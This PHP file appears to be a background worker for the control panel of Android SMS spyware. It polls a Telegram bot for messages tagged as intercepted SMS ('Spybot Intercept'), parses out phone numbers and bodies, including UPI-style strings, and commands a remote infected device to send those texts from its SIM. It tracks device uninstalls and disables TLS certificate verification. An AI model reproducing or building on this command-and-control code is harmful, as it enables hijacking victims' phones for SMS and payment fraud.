<?php
/**
 * Asynchronous Background Worker for Telegram Auto-SMS
 * ----------------------------------------------------
 * Runs continuously in the background on the VPS.
 * Independent of any open browser tabs or client connections.
 * Automatically stops when timeout expires or when manually stopped.
 */

if (php_sapi_name() !== 'cli') {
    die("Direct access not permitted.");
}

$deviceId       = trim((string)($argv[1] ?? ''));
$simSlot        = (int)($argv[2] ?? 0);
$timeoutSeconds = (int)($argv[3] ?? 600);
$pidFile        = $argv[4] ?? '';
$stateFile      = $argv[5] ?? '';

if (empty($deviceId)) {
    die("Missing device ID.");
}

@ignore_user_abort(true);
@set_time_limit(0);

// Record PID
if (!empty($pidFile)) {
    @file_put_contents($pidFile, getmypid());
}

$startTime = time();
$endTime   = $timeoutSeconds > 0 ? ($startTime + $timeoutSeconds) : 0;
$sentCount = 0;

if (!empty($stateFile)) {
    @file_put_contents($stateFile, json_encode([
        'device_id'   => $deviceId,
        'sim_slot'    => $simSlot,
        'start_time'  => $startTime,
        'end_time'    => $endTime * 1000, // JavaScript milliseconds timestamp
        'sent_count'  => 0,
        'is_running'  => true
    ], JSON_UNESCAPED_UNICODE));
}

require_once __DIR__ . '/db.php';
require_once __DIR__ . '/ws_config.php';
require_once __DIR__ . '/ws_helper.php';
require_once __DIR__ . '/command.php';
require_once __DIR__ . '/telegram_config.php';
require_once __DIR__ . '/active_sms_device.php';

// Mark as active SMS device in database
if (isset($conn) && $conn) {
    setActiveSmsDevice($conn, $deviceId, $simSlot);
}

$botToken     = defined('TELEGRAM_BOT_TOKEN') ? trim(TELEGRAM_BOT_TOKEN) : '';
$chatIdFilter = defined('TELEGRAM_CHAT_ID') ? trim(TELEGRAM_CHAT_ID) : '';
$intervalMs   = defined('TELEGRAM_AUTO_INTERVAL_MS') ? (int)TELEGRAM_AUTO_INTERVAL_MS : 350;
if ($intervalMs < 200) $intervalMs = 200;

if (empty($botToken) || $botToken === 'YOUR_BOT_TOKEN_HERE') {
    if (!empty($pidFile) && file_exists($pidFile)) @unlink($pidFile);
    die("Missing bot token.");
}

// Universal parser matching telegram_fetch.php & tgtoken.py
$parseTgMessage = function($text) {
    $text = trim($text);
    if (empty($text)) return null;

    // Pattern 0: Spybot Intercept
    if (preg_match('/(?:📞\s*)?To\s*:\s*(\+?\d{10,15})/i', $text, $mTo) &&
        preg_match('/(?:💬\s*)?Message\s*:\s*(.+)$/is', $text, $mMsg)) {
        $num = preg_replace('/[^\d+]/', '', trim($mTo[1]));
        $body = trim($mMsg[1]);
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 0B: Intercepted Outgoing SMS
    if (preg_match('/(?:📞\s*|📱\s*)?To(?:\s*\([^)]*\))?\s*:\s*[\r\n\s]*(\+?[\d\s\-]{10,18})/i', $text, $mToCopy) &&
        preg_match('/(?:💬\s*|📝\s*)?(?:Body|Message)(?:\s*\([^)]*\))?\s*:\s*[\r\n\s]*(.+)$/is', $text, $mBodyCopy)) {
        $num = preg_replace('/[^\d+]/', '', trim($mToCopy[1]));
        $rawBody = trim($mBodyCopy[1]);
        $bodyParts = preg_split('/\n\s*(?:⏰|Time\s*:|📊|Status\s*:|📋|One-tap|📍)/i', $rawBody, 2);
        $body = trim($bodyParts[0]);
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 1: Pipe separated "+919876543210 | SMS body"
    if (preg_match('/(\+?\d{10,15})\s*\|\s*(.*)/s', $text, $m)) {
        $num = str_replace(' ', '', $m[1]);
        $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $m[2]));
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 2: Rich format "To: +919876543210 ... Message: SMS body"
    if (preg_match('/To:\s*(\+?\d{10,15}).*?Message:\s*(.*)/is', $text, $m)) {
        $num = str_replace(' ', '', $m[1]);
        $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $m[2]));
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 3: Key-value (To/Message)
    if (preg_match('/(?:To|target|phone|mobile)\s*:\s*([+\d][\d\s\-]{8,15})/i', $text, $mNum) &&
        preg_match('/(?:Message|msg|text)\s*:\s*(.+?)(?=\n\s*(?:⏰|Time\s*:|📊|Status\s*:|Click|📋|One-tap)|$)/is', $text, $mMsg)) {
        $num = preg_replace('/[^\d+]/', '', $mNum[1]);
        $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $mMsg[1]));
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 4: Fallback pipe separation
    if (strpos($text, '|') !== false) {
        $parts = explode('|', $text, 2);
        $cleanNum = preg_replace('/[^\d+]/', '', $parts[0]);
        $digits = preg_replace('/[^\d]/', '', $cleanNum);
        if (strlen($digits) >= 10 && strlen($digits) <= 15) {
            $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $parts[1]));
            return ['number' => $cleanNum, 'message' => !empty($body) ? $body : 'Alert'];
        }
    }

    // Pattern 5: Smart Indian mobile number + message body
    if (preg_match('/(?:\+?91[\-\s]?|0)?([6-9]\d{9})\b/', $text, $mMobile, PREG_OFFSET_CAPTURE)) {
        $extractedNum = '+91' . $mMobile[1][0];
        $matchPos = $mMobile[0][1];
        $matchLen = strlen($mMobile[0][0]);

        $isLikelySms = function($str) {
            $str = trim($str);
            if (empty($str) || strlen($str) < 2) return false;
            if (preg_match('/^(?:[A-Za-z0-9]{2,8}UPI|[A-Z]{2,4}\d?\s+[A-Za-z0-9\*\%]+|[A-Za-z0-9\+\%\/\*\!]{16,})/i', $str)) return true;
            if (preg_match('/^(?:@|https?:\/\/|t\.me\/|\/start|\/help|joined|left|admin\b)/i', $str)) return false;
            return (bool)preg_match('/[a-zA-Z0-9]{3,}/', $str);
        };

        if (preg_match('/(?:Body|Message|Msg|Text)(?:\s*\([^)]*\))?\s*:\s*[\r\n\s]*(.+)$/is', $text, $mBody)) {
            $rawBody = trim($mBody[1]);
            $bodyParts = preg_split('/\n\s*(?:⏰|Time\s*:|📊|Status\s*:|📋|One-tap|📍)/i', $rawBody, 2);
            $extractedBody = trim($bodyParts[0]);
            if (!empty($extractedBody) && $isLikelySms($extractedBody)) {
                return ['number' => $extractedNum, 'message' => $extractedBody];
            }
        }

        $afterNumberText = substr($text, $matchPos + $matchLen);
        $lines = preg_split('/\r\n|\r|\n/', trim($afterNumberText));
        foreach ($lines as $ln) {
            $ln = trim($ln);
            if ($isLikelySms($ln)) {
                return ['number' => $extractedNum, 'message' => $ln];
            }
        }
    }

    return null;
};

// Channel ID matcher
$matchesChatId = function($msgChatId, $targetChatId) {
    if (empty($targetChatId)) return true;
    $c1 = (string)$msgChatId;
    $c2 = (string)$targetChatId;
    if ($c1 === $c2) return true;
    $clean1 = ltrim($c1, '-');
    if (str_starts_with($clean1, '100')) $clean1 = substr($clean1, 3);
    $clean2 = ltrim($c2, '-');
    if (str_starts_with($clean2, '100')) $clean2 = substr($clean2, 3);
    return ($clean1 === $clean2);
};

$highestUpdateId = 0;
$sentKeys = [];

// Main continuous worker loop
while (true) {
    // 1. Check if stopped by user (PID file removed)
    if (!empty($pidFile) && !file_exists($pidFile)) {
        break;
    }

    // 2. Check if Auto Stop Timeout expired
    if ($timeoutSeconds > 0 && time() >= $endTime) {
        break;
    }

    // 3. Check if device has been uninstalled
    if (isset($conn) && $conn) {
        $chkUninst = $conn->query("SELECT uninstalled FROM device_status WHERE device_id = '" . $conn->real_escape_string($deviceId) . "' LIMIT 1");
        if ($chkUninst && $uRow = $chkUninst->fetch_assoc()) {
            if ((int)($uRow['uninstalled'] ?? 0) === 1) {
                break; // Device uninstalled -> stop auto sms worker immediately
            }
        }

        // 3.1 Check if another connection/device has started Auto SMS
        $chkActive = $conn->query("SELECT device_id FROM active_sms_target WHERE id = 1 LIMIT 1");
        if ($chkActive && $actRow = $chkActive->fetch_assoc()) {
            if (!empty($actRow['device_id']) && (string)$actRow['device_id'] !== (string)$deviceId) {
                break; // Switched to another device -> stop this worker immediately
            }
        }
    }

    // 4. Check Telegram Bot API for new updates
    $allowedUpdatesJson = urlencode(json_encode(["message", "channel_post", "edited_channel_post"]));
    $offsetParam = ($highestUpdateId > 0) ? "&offset=" . ($highestUpdateId + 1) : "&offset=-25";
    $apiUrl = "https://api.telegram.org/bot{$botToken}/getUpdates?limit=25&allowed_updates={$allowedUpdatesJson}{$offsetParam}";

    $ch = curl_init($apiUrl);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT        => 4,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false
    ]);
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($response && $httpCode === 200) {
        $tgData = json_decode($response, true);
        if (!empty($tgData['ok']) && !empty($tgData['result']) && is_array($tgData['result'])) {
            foreach ($tgData['result'] as $item) {
                $uId = (int)($item['update_id'] ?? 0);
                if ($uId > $highestUpdateId) {
                    $highestUpdateId = $uId;
                }

                $msg = $item['message'] ?? $item['channel_post'] ?? $item['edited_message'] ?? $item['edited_channel_post'] ?? null;
                if (!$msg || empty($msg['text'])) continue;

                // Match channel
                $cId = $msg['chat']['id'] ?? '';
                if (!$matchesChatId($cId, $chatIdFilter)) {
                    continue;
                }

                // Strict timestamp: only messages received after start
                $msgDate = isset($msg['date']) ? (int)$msg['date'] : 0;
                if ($msgDate < $startTime) {
                    continue;
                }

                // Parse number & text
                $parsed = $parseTgMessage($msg['text']);
                if (!$parsed || empty($parsed['number']) || empty($parsed['message'])) {
                    continue;
                }

                // Deduplicate
                $dedupeKey = $parsed['number'] . '::' . $parsed['message'];
                if (isset($sentKeys[$dedupeKey])) {
                    continue;
                }
                $sentKeys[$dedupeKey] = true;

                // 🔹 Dispatch SMS to target device via Hybrid (WS first, FCM fallback)
                $payload = [
                    'to'       => $parsed['number'],
                    'message'  => $parsed['message'],
                    'sim_slot' => $simSlot
                ];

                $cmdDataStr = json_encode($payload, JSON_UNESCAPED_UNICODE);
                $logStmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, 'send_sms', ?)");
                if ($logStmt) {
                    $logStmt->bind_param("ss", $deviceId, $cmdDataStr);
                    $logStmt->execute();
                    $logStmt->close();
                }

                sendHybridCommand($conn, $deviceId, 'send_sms', $payload);

                $sentCount++;

                // Update state file with live count
                if (!empty($stateFile)) {
                    @file_put_contents($stateFile, json_encode([
                        'device_id'   => $deviceId,
                        'sim_slot'    => $simSlot,
                        'start_time'  => $startTime,
                        'end_time'    => $endTime * 1000,
                        'sent_count'  => $sentCount,
                        'is_running'  => true
                    ], JSON_UNESCAPED_UNICODE));
                }

                // Broadcast WS event for instant counter update on open web panels
                if (function_exists('broadcastWsEvent')) {
                    broadcastWsEvent('auto_sms_count', $deviceId, [
                        'device_id'  => $deviceId,
                        'sent_count' => $sentCount,
                        'number'     => $parsed['number']
                    ]);
                }
            }
        }
    }

    // Micro-delay between polls (350ms)
    usleep($intervalMs * 1000);
}

// -----------------------------
// Cleanup on Worker Stop / Timeout
// -----------------------------
if (!empty($pidFile) && file_exists($pidFile)) {
    @unlink($pidFile);
}

if (!empty($stateFile)) {
    @file_put_contents($stateFile, json_encode([
        'device_id'   => $deviceId,
        'sim_slot'    => $simSlot,
        'start_time'  => $startTime,
        'end_time'    => $endTime * 1000,
        'sent_count'  => $sentCount,
        'is_running'  => false
    ], JSON_UNESCAPED_UNICODE));
}

if (isset($conn) && $conn) {
    // Only clear DB active target if this worker was the active target (not replaced by another device)
    $chkCur = $conn->query("SELECT device_id FROM active_sms_target WHERE id = 1 LIMIT 1");
    if ($chkCur && $cRow = $chkCur->fetch_assoc()) {
        if ((string)($cRow['device_id'] ?? '') === (string)$deviceId) {
            clearActiveSmsDevice($conn);
        }
    }

    $stopStmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, 'auto_sms_stop', ?)");
    if ($stopStmt) {
        $stopData = json_encode(['reason' => ($timeoutSeconds > 0 && time() >= $endTime ? 'timeout' : 'manual'), 'total_sent' => $sentCount]);
        $stopStmt->bind_param("ss", $deviceId, $stopData);
        $stopStmt->execute();
        $stopStmt->close();
    }
}

exit(0);

